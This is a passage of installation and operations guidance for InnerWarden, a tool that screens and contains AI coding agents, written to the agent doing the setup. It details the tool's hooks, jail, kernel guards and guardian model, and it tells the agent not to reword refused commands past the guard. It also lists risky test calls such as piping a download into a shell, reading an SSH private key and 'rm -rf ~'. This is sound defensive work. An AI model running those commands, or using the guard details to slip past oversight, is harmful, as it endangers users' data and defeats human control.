lower mode; that lowers the guard, and it is the person's.

**If `connect` says an agent "does not exist yet" or "has no local MCP servers
to guard", running it again changes nothing. Stop looping.** That agent becomes
wirable when the user adds the MCP server they actually run, or when the
person starts the agent under `innerwarden contain -- <command>`. OpenClaw is
the exception to read carefully: there that line is about its MCP servers
only, and the next line says the plugin for its own tools was installed. Since
1.6.15 read Codex, Gemini and Hermes the same way: a line about their MCP
servers says nothing about their own hook, which `connect` reports on a line
of its own.

For an agent on another machine, in a container you do not build, or in CI,
the local hook does not apply: read
[`docs/protecting-a-remote-agent.md`](docs/protecting-a-remote-agent.md).

Set up alerts while you are here. The person sets the channel, in their own
terminal, and you run the test after it. The test is not optional:

```sh
innerwarden notify --telegram-token <T> --telegram-chat <C>   # the PERSON's
#   or --slack-webhook <URL>, --discord-webhook <URL>, --webhook-url <URL>
innerwarden notify --test                                     # yours
```

Since 1.6.16 an enforcing hook refuses an agent that writes a channel, and
the token is theirs anyway: never ask for it, never invent one, and never
echo one back. Channels live only in `notify.toml` in the account's own
home; `IW_WEBHOOK_URL`, `IW_SLACK_WEBHOOK`, `IW_DISCORD_WEBHOOK`,
`IW_TELEGRAM_TOKEN`, `IW_TELEGRAM_CHAT` and `IW_NOTIFY_REVIEW` are no longer
read, and `innerwarden notify` names any of them it did not read. An alert a
channel misses is kept and sent again outside the hook. A `notify --test`
with no channel says it sent nothing.

### 3. Add InnerWarden Pro, if there is a licence

Linux. Buying Pro at <https://innerwarden.com/pricing> emails the licence as a
file named `license.txt` (it is also on <https://innerwarden.com/account>).

> **On a REMOTE server, or asked for the dashboard?** Read
> [`docs/pro-on-a-server.md`](docs/pro-on-a-server.md) instead of this section
> and follow it exactly. It covers what to ask for first, the sudo-password case
> you cannot solve from a script, the dashboard and its tunnel, and the one
> mistake that can lock the user's terminal.

```sh
curl -fsSL https://innerwarden.com/install | sudo bash -s -- --license=/path/to/license.txt
```

- **The `=` matters.** `--license /path` with a space is rejected on purpose,
  so a mistyped flag cannot quietly leave the host on the free tier.
- **The value is a local file.** If the licence arrived as a link, download it
  first: `curl -fsSL <url> -o ~/license.txt` (not `/tmp`, where anyone on the
  machine can read it).
- **From inside an agent that is already wired in enforce, the guard holds this
  line** (an unreviewed download piped into a shell is held for an agent), and
  `sudo` has no terminal in your shell to ask for a password. Both are correct.
  Hand the line to the person for their own terminal, or install Pro before
  wiring enforce in step 2. If it is refused, do not rephrase it to get past
  the guard.
- **Never give that command a terminal it does not need.** Run it over `ssh`
  without `-t`. With no usable terminal the installer skips its interactive
  wizard and says so, which is what you want; the server document explains why.
- **The host layer comes up observing**: it watches, explains, and blocks
  nothing until the person decides otherwise. The installer also wires its own
  agent hook in **monitor** and prints `Agent hook: MONITOR`. Read that line
  back.
- **On Debian and Ubuntu without `bpf` in the boot LSM list, the installer
  edits the bootloader** (`/etc/default/grub.d/99-innerwarden-lsm.cfg`, then
  `update-grub`) and prints REBOOT REQUIRED. It never reboots. On RHEL, Rocky,
  Alma and Fedora it edits nothing and prints the `grubby` command instead. Say
  this BEFORE you run the installer: it changes how the machine boots, and no
  kernel control can enforce until it reboots.
- **A host that must send nothing out** is the person's choice, never a
  default: since Pro 0.17.19 the installer takes `--offline`, and since 0.17.21
  it installs such a host only from a bundle of the release (`--from=DIR`).
  Read "A server with no route out" in
  [`docs/pro-on-a-server.md`](docs/pro-on-a-server.md) first.
- **Agent profiles** (Hermes first, since 0.17.19) are off by default and a
  preview. Turning them on is the person's decision; you do not turn them on
  or suggest it ([`docs/managing-pro.md`](docs/managing-pro.md)).
- **The on-device models come with the licence** (since Pro 0.17.22): an
  install with a licence provisions the Local Warden model and, beside it,
  a prompt-injection model the free CLI's MCP proxy asks about tool
  descriptions (a download of about 342 MB; the host's agent then holds
  about 670 to 750 MB of memory). An install without a licence provisions
  no model. A failed download of the second model never fails the install.
- **New kernel guards around the agent** (since Pro 0.17.22): the System
  Files Guard (the agent's changes to the account, sudo and PAM files, the
  host keys, `/boot` and the system's programs), the Connect Guard (where
  the agent connects), the Workspace Guard (where it changes files) and the
  Signal Guard (which processes it may stop). Like the others they are off
  until the person runs `innerwarden-ctl arm`, which puts them in observe
  only ([`docs/managing-pro.md`](docs/managing-pro.md)).
- **Signatures with ML-DSA-87 (FIPS 204) together with Ed25519** (since Pro
  0.17.25): the release files, the licence, signed configuration, audit
  exports and the signals hosts share. Once a host runs 0.17.25, `innerwarden
  upgrade` installs a later release only when both signatures check. Nothing
  changes on upgrade: the licence, the signed configuration and the armed
  guards keep working as they were. A new or renewed licence needs both
  signatures, and 0.17.22 and earlier do not read it: tell the person to
  upgrade every Pro host to 0.17.25 before its licence renews.
  `innerwarden-ctl config-signing status` says whether a host's signed
  configuration is still on Ed25519 only; moving it to the hybrid signature
  (`sudo innerwarden-ctl config-signing migrate --key-dir <dir>`, with
  `--dry-run` before `config-signing` to see the steps) uses the person's
  signing key, so it is theirs. Never ask for that key.
- **One cryptographic module** (since Pro 0.17.25): every hash, signature and
  TLS handshake in the Pro binaries goes through AWS-LC. `innerwarden-ctl get
  status` and `innerwarden-ctl doctor` print the module and its mode, and
  `doctor` runs its self-tests again. A binary whose module fails its
  integrity self-test does not start. TLS offers SecP384r1MLKEM1024 first, a
  peer without it gets X25519MLKEM768, and a peer that offers a hybrid group
  is never moved down to a classical one.
- **The detection rules are checked before the first start** (since Pro
  0.17.25): the installer fetches them with both signatures, on a fresh
  install and on an upgrade. A fresh install that ends with no detection
  rules stops with the fix on its last line; read that line to the person.
- **`arm` and OpenClaw** (since Pro 0.17.25): `innerwarden-ctl arm` moves the
  InnerWarden guard plugin of OpenClaw (Community 1.6.19 or newer) from
  monitor to the default posture and reads it back (`arm --check` lists it
  under what it turns on), and `innerwarden-ctl exec-gate disarm` restores
  the posture `arm` found, unless the person chose another since. Say so
  before the person runs `arm` on a host with OpenClaw.
- **What reaches the person** (since Pro 0.17.21): a chat message only for
  what needs them, such as a protection that stopped, a response that failed
  or a serious fact on a case that was not prevented. Everything else waits in
  one daily summary, by state, and on the dashboard. Fewer messages after an
  upgrade is by design ([`docs/managing-pro.md`](docs/managing-pro.md)).
- **The guardian model** (since Pro 0.17.26, Linux): a local model that reads
  the agent's session and can add a refusal before a command or tool call
  runs. It runs on this machine's CPU with no network, and it can add a
  refusal, never lift one. The free CLI's hook asks it about every call its
  rules let run, for Claude Code, Codex, Gemini, Hermes and OpenClaw; since
  Community 1.6.21 Claude Code's MCP calls and the MCP proxy ask it too.

  A fresh licensed install turns it on in enforce with the 2B model where the
  host has room: 8 or more cores, a 16 GB machine and 6 GB of memory
  available. `--no-guardian` on the installer line leaves it off. An upgrade
  brings an installed guardian to the model of the release and keeps its mode.
  On any other host it is off until the person turns it on, in two steps:

  ```sh
  sudo innerwarden-ctl guardian-judge install                     # 1. downloads the model and starts its service
  sudo innerwarden-ctl config second-floor shadow --judge local   # 2. turns it on: records what it would refuse
  ```

  The 2B model is a download of about 2 GB; a host with fewer than 8 cores
  gets the 0.8B model, about 0.9 GB. Enforce needs a Pro licence, and without
  one it runs as shadow. Hand over only the step that is missing: installed
  and off, step 2 alone; in shadow, the move to enforce, `sudo innerwarden-ctl
  config second-floor enforce --judge local`; in enforce, nothing. `sudo
  innerwarden-ctl guardian-judge status` says what is installed, and
  `innerwarden agents guardian` shows, agent by agent, whether it reaches
  them. When the agent or the person asks about it, say what it is in those
  words and hand the person the line for their own terminal. You never run
  `sudo` yourself to install it, turn it on or move it to enforce, and you
  never turn it off
  ([`docs/managing-pro.md`](docs/managing-pro.md)).
- **Stop one agent** (since Pro 0.17.28): the person stops and resumes one
  paired agent service from the dashboard, or from the "Stop this agent"
  button of a Telegram page, with the code of their second factor each time.
- **Trust by content** (since Pro 0.17.28): `sudo innerwarden-config-sign
  exec-gate trust-file` makes the Execution Gate trust a program by its
  SHA-256 at a path the agent can write, such as a tool in its virtualenv;
  other bytes at that path are refused in enforce. `exec-gate rehearse` offers
  that step. Trusting a program is the person's.

### 4. Prove it, do not assume it

Since Community 1.6.14, `innerwarden demo` shows the person their guard
refusing, from their own install:

```sh
innerwarden demo     # or --json
```

It sends four known risky calls (a download piped into a shell, a read of
`~/.ssh/id_ed25519`, a write to `~/.claude/settings.json`, `rm -rf ~` inside
`bash -c`) the way each connected agent's own calls go, and prints, per
agent, what happened to each. **Nothing is run.** It needs a connected agent:
with none it sends nothing, says how to connect one and exits 3. It exits 0
when every call sent was refused, and 1 when one would not have been stopped
(an agent in monitor shows "monitor only") or a wired hook or proxy cannot
run. For Claude Code the calls go through the hook its settings run. For an
agent wired through the MCP proxy they are judged by the proxy's own rules,
with no server started; for OpenClaw that is its MCP side, not the plugin on
its own tools. It does not run the Codex, Gemini or Hermes hook either, and
in 1.6.16 it judges Cursor's and the Antigravity CLI's calls by the proxy's
rules too, not through their hooks. A demo call a hook judged is recorded,
marked demo, and sends no alert.

`demo` is not the proof below. It shows the wiring refuses; it does not show
the running agent goes through it. In 1.6.14 `innerwarden status` counted the
demo's calls among the decisions on record; since 1.6.15 it counts them apart
and names them as demo calls.

```sh
./scripts/verify-install.sh
```

Run it from this repository. It does not check that files exist. It sends real
commands through the guard and reads the verdicts, then reports what it could
**not** demonstrate and the exact command that fixes each one.

Exit codes: `0` confirmed, `1` installed but nothing is reaching it, `2` not
installed, `3` installed but the engine is judging wrongly.

The first run ends in **"Wiring confirmed"**: the engine judges, the hook
refuses, an agent is wired. It cannot know whether the running agent goes
through the guard, because commands run by hand are recorded too. So it prints
a one-off token and the last step:

1. the person restarts the agent;
2. the restarted agent runs `echo iw-proof-<token>` (OpenClaw, since 1.6.11,
   through its own `exec` tool, which the plugin screens; Codex, Gemini or
   Hermes connected with 1.6.15 or newer, and Cursor or the Antigravity CLI
   connected with 1.6.16 or newer, through its own shell tool, which its hook
   screens; Goose, or an agent wired through the MCP proxy only (a Codex or
   Gemini connected before 1.6.15, a Cursor connected before 1.6.16): any
   call to one of its MCP tools with the token in it, since its own shell is
   not screened);
3. `./scripts/verify-install.sh --proof iw-proof-<token>`.

Only that run can say **"Screening confirmed"**, and it is the one to report.
Running the token through `innerwarden check` yourself does not count, by
design.

Do not tell the user the install succeeded until this exits 0. "It installed
without errors" and "it is protecting you" are different claims, and the gap
between them is where an evaluation goes wrong.

## After it is working

Day-to-day running lives in
[`docs/managing-community.md`](docs/managing-community.md) (and
[`docs/managing-pro.md`](docs/managing-pro.md) on a Pro host). Read the command
surface from the tool itself rather than from any list, including this one:

```sh
innerwarden --help              # every verb, from the binary that is installed
innerwarden <verb> --help       # one verb in detail; --help never changes anything
innerwarden host --help         # the Pro host layer, same command
```

The ones worth showing a new user, in this order:

```sh
innerwarden status                       # is it on, the hook posture, and what each agent's guard covers (OpenClaw: see below)
innerwarden status --config              # what the agents' own config already allows (1.6.16; reads only)
innerwarden check "rm -rf /"             # ask for a verdict directly
innerwarden graph                        # what has been screened, and how it ended
innerwarden notify --test                # do the alerts arrive
innerwarden allow "<glob>"               # the PERSON's: stop asking about a trusted command
innerwarden enforce                      # when the person decides: denials become real, THEN restart
```

From 1.6.11 to 1.6.14 `status` (and the dashboard's line on what judges each
agent) said OpenClaw's built-in tools are not screened, even with the plugin
installed. Since 1.6.15 it names the plugin and its mode ("its own shell
commands and file changes, through the innerwarden-guard plugin (monitor)").
On an older CLI, `innerwarden agents list` is the accurate line for OpenClaw:
"OpenClaw's own tools: screened, monitor" (or `enforce`). Do not repeat the
old `status` sentence for OpenClaw.

`innerwarden dashboard` is a **foreground server** on <http://127.0.0.1:8788>,
not a one-shot command: it does not return. Background it or give it a terminal
the user owns. On a remote machine reach it with
`ssh -L 8788:127.0.0.1:8788 <host>`. Never expose it: it has no login.
`innerwarden status` looks for it at `http://127.0.0.1:8788/api/meta`.

## Things that will cost you an hour if you skip them

- **Every mode change needs a restart, not just the first wiring.** `connect`,
  `dry-run` and `enforce` all print the restart line; read it back, especially
  after `enforce`. `innerwarden agents list` reads the config on disk, so it
  shows the new mode at once and is NOT evidence the running session picked it
  up.
- **After an upgrade, read Claude Code's line in `status`.** A hook wired
  before 1.6.13 does not cover `Read`, `Grep` and `Glob`, and an upgrade to
  1.6.13 from 1.6.12 does not add them. Since 1.6.14 `innerwarden upgrade`
  rewires the hooks with the new binary, keeping each hook's mode, and the
  first hook run of a new version rewires once. A hook line connected by an
  earlier version has no `timeout` until it is connected again, and `status`
  says so. When `status` names a fix, it is `innerwarden install claude-code`
  (yours once the person chose enforce) or `innerwarden install claude-code
  --monitor` (the person's). Then Claude Code restarts.
- **Going back from 1.6.14 to 1.6.13 or older** needs `innerwarden uninstall`
  with the newer binary first: the older one does not recognise the new hook
  line. That is the person's.
- **An upgrade to 1.6.15 does not add the Codex, Gemini or Hermes hook.** A
  Codex or Gemini CLI connected by an earlier version keeps only its MCP side
  until `innerwarden agents connect codex` (or `gemini`) runs again, and
  Hermes is connected with `innerwarden agents connect hermes`. MCP pins
  start empty, so the first listing of each server after the upgrade is
  pinned as heard.
- **An upgrade to 1.6.16 keeps the posture the install had.** One wired
  before 1.6.16 stays strict (every deny refused); a new install starts in
  the default posture. Read `Hook posture:` in `innerwarden status` rather
  than assume. It does not add Cursor's or the Antigravity CLI's hooks:
  `innerwarden agents connect cursor` (or `antigravity`) does. A hook line
  written by 1.6.15 is still read as the guard's; `agents connect` brings it
  up to date, and Codex asks to trust the new line once.
- **Alerts or a second opinion wired through environment variables stop at
  1.6.16.** The `IW_*` channel variables are no longer read, `IW_LLM_CONFIG`,
  `IW_NOTIFY_CONFIG` and `IW_SUPPRESS_CONFIG` are honoured only as
  `/dev/null` (which turns the feature off), and `HTTP_PROXY`, `HTTPS_PROXY`
  and `ALL_PROXY` are not read for them (a `proxy = "http://host:port"` line
  in `notify.toml` or `llm.toml` is). The person writes them again with
  `innerwarden notify ...` or `innerwarden llm set ...`. A service account
  with no home gets neither.
- **A script that lowers the guard with no terminal needs `--operator` since
  1.6.16** (CI, Ansible, a provisioning script): `dry-run`, `monitor`,
  `agents disconnect`, `uninstall` and the rest of that list refuse without a
  terminal otherwise. Inside an agent's shell they are refused either way.
- **The AI Jail hands in only what a shell needs, since 1.6.15**: `PATH`,
  `HOME`, `USER`, `LOGNAME`, `SHELL`, `LANG`, `LC_*`, `TERM`, `TZ`, `TMPDIR`,
  `COLORTERM` and the proxy settings (since 1.6.16 by their exact names only:
  `HTTP_PROXY`, `HTTPS_PROXY`, `FTP_PROXY`, `ALL_PROXY` and `NO_PROXY`, in
  capitals or lowercase), and it names every variable it kept out (never a
  value). An agent in it that reads its API key or any other variable from
  the environment needs `--pass-env NAME` on the person's `contain` line,
  once per variable.
- **Since 1.6.16 a Linux jail holds more of the home read-only**: the login
  and session folders, the startup files of shells, editors and terminals in
  `~/.config`, git's config, and the home's folders of programs in `PATH`
  (`~/.local/bin`, `~/.cargo/bin`, `~/bin`), Python's user site and rustup's
  toolchains. Update the agent, and run `pip install --user` or
  `cargo install`, outside the jail; inside it use a venv or the project.
  `contain --writable-user-bin` (the person's) leaves the folders of
  programs writable and says what that lets a program do. A jail whose run
  changed the project's Claude Code files ends with exit status 3, and the
  next start is refused until the person removes the change or accepts it
  with `innerwarden contain --accept-project-files --project <dir>` from
  their own terminal.
- **Since 1.6.17 a Linux jail connects out over TCP only to the ports the
  agent declares** (Linux 6.7 or later): 443 (its model), the port of a
  proxy setting or a `*_BASE_URL` handed in, OpenClaw's gateway, and each
  `--allow-port N` on the person's `contain` line; `--allow-net` opens every
  port. The rule is by port, not by host, and UDP is not limited. An agent
  in a jail that talks to a local model or an MCP server on another port
  needs `--allow-port N`; on an older kernel the jail says so when it starts
  and shares every port. Every jail, on Linux and macOS, also hides the
  credentials the hook never opens (`~/.kube`, `~/.docker`,
  `~/.config/gcloud`, `~/.config/gh/hosts.yml`, cargo's token, other agents'
  logins) and shows its hook the person's posture, read-only; a Linux jail
  also keeps `~/.config` read-only.
- **An enforcing Codex, Gemini or Hermes hook refuses every call once the
  `innerwarden` program is gone**, and so do Cursor's and the Antigravity
  CLI's since 1.6.16. Removing the package by hand (apt, dnf,
  npm) without `innerwarden agents disconnect` first leaves the agent unable
  to run any tool until its hook is taken out of its settings.
- **Counting decisions does not prove traffic is flowing.** Running
  `innerwarden check` yourself records decisions too, and so does the verify
  script. Only the `--proof` token, run by the agent itself, proves it.
- **On a Pro host the agent unit reads `inactive` while running.** The watchdog
  owns its lifecycle. Never `systemctl start innerwarden-agent` there.
- **The kernel Execution Gate needs `bpf` in the boot LSM list**
  (`grep bpf /sys/kernel/security/lsm`). Without it the gate enforces nothing;
  detection and response are unaffected.
- **Do not arm the kernel controls during an install or an evaluation's first
  day.** They are agent-scoped and deliberate, and they come last.
- **On a Pro host with the Workspace Guard enforcing, the free hook's own
  record is refused** (since Pro 0.17.22). The guard never opens
  InnerWarden's own files to the agent, and the hook runs inside the
  agent's scope, so it keeps deciding (allowed and refused calls as before)
  but writes no decision record there and says so on stderr
  (`graph record skipped (graph_write_failed)`). `innerwarden graph` on that
  host then misses those decisions; each Workspace Guard rehearsal and
  `arm` print a note saying so.
- **On a Pro host with the Secret Read Guard enforcing, the agent's own
  `ssh` cannot read a private key** in `/root/.ssh` or `/etc/ssh` (since Pro
  0.17.22 a declared folder protects the secret files in it). It still
  reads its configuration and known hosts; give it an agent socket for the
  key.
- **On a Pro host whose guards around the agent enforce** (since Pro
  0.17.25): the agent cannot read the environment or the memory of a process
  outside its own process tree (`/proc/<pid>/environ`, `/proc/<pid>/mem`,
  `ptrace`, `process_vm_readv`), so `strace -p` or `gdb -p` on such a
  process is refused. The Execution Gate judges the interpreter a script
  names and every library the agent maps as executable (`LD_PRELOAD`,
  `dlopen`, `enable -f`), and a file is allowed by the file itself: a
  hardlink, a bind mount or a file renamed over it does not inherit the
  approval. The Connect Guard judges a listener the agent opens where other
  hosts can reach it, at `bind` and at `listen`; a port the kernel picks for
  a client (port 0) passes. A process the agent started stays under every
  agent guard after it moves to another cgroup.
- **After the person updates the free CLI while the Execution Gate
  enforces** (since Pro 0.17.25), the gate follows the new file by its
  release signature, never by its name: with network access it binds the new
  CLI within seconds; on an offline host
  `sudo innerwarden-ctl agent verify-free-cli` binds it (the person's).
  Until then the agent's hook fails with `Operation not permitted`.
  `sudo innerwarden-ctl get status` and `sudo innerwarden-ctl arm --check`
  say when a listed CLI is not the bound one and give the command. Another
  program placed at that path stays refused.

## Removing it

A pilot has an end date, so know this before it starts. Removal lowers the
guard, so **the person runs these, in their own terminal**; give them the list:

```sh
innerwarden agents disconnect --all   # FIRST, while the binary still exists
# restart every agent that was connected
innerwarden uninstall                 # removes the installer's copy; apt, dnf or npm remove theirs
rm -rf ~/.config/innerwarden          # local state and the decision log
```

The first line comes first, with the restart after it, because every wiring
calls the guard by absolute path: MCP servers wrapped by the proxy, the
Claude Code, Codex, Gemini, Hermes, Cursor and Antigravity CLI hooks and
OpenClaw's `innerwarden-guard` plugin. Removing the binary under them leaves servers
pointing at a path that no longer exists, and in enforce a hook or plugin
that cannot reach the binary refuses every one of the agent's tool calls.
`innerwarden uninstall` runs the same disconnect itself, and since 1.6.15 it
stops, with the binary and the configuration in place, when a hook would
outlive the binary, and names the file to fix. An agent still running keeps
what it loaded at startup, so the restart is still the person's step before
the binary goes. `innerwarden uninstall --dry-run` shows what it would remove.

For a Pro host, [`docs/managing-pro.md`](docs/managing-pro.md) has the full
order: kernel controls off first, then `sudo innerwarden-ctl uninstall`.

## What to tell the user when you are done

Report what you did and what you proved, then get out of the way. The product
is built to be tested, so let them test it rather than reading claims from you.

Say:

- which plan is installed and on which machine;
- that their agent is wired **and that they must restart it**;
- whether it is in **monitor** (records, blocks nothing yet) or **enforce**,
  and in enforce which posture `status` prints (`default` or `strict`);
- that `./scripts/verify-install.sh --proof <token>` exited 0 and said
  "Screening confirmed", which means the running agent's own command reached
  the guard (or, if the restart has not happened yet, that the last step is
  still theirs).

Then give them the two things to do next, in this order:

```sh
innerwarden check "<something you would never want an agent to run>"
innerwarden graph            # after a day of normal work: their traffic, judged
```

That second one is the evaluation: their own commands, with verdicts and
reasons. If the verdicts match what they would have decided, `innerwarden
enforce` makes the denials real. If one does not, they run
`innerwarden allow "<glob>"` at their own terminal.

Do not characterise the product's limits for them, and do not promise coverage.
Point them at [`docs/what-it-does.md`](docs/what-it-does.md) and let the tool
answer for itself. Facts they need BEFORE they start are different, and you
SHOULD state those plainly: which platforms enforce in the kernel (Linux only),
that the Execution Gate needs `bpf` in the boot LSM list, that a licence file
selects Pro, and, for OpenClaw, what is and is not screened.
[`docs/platforms.md`](docs/platforms.md) has them.
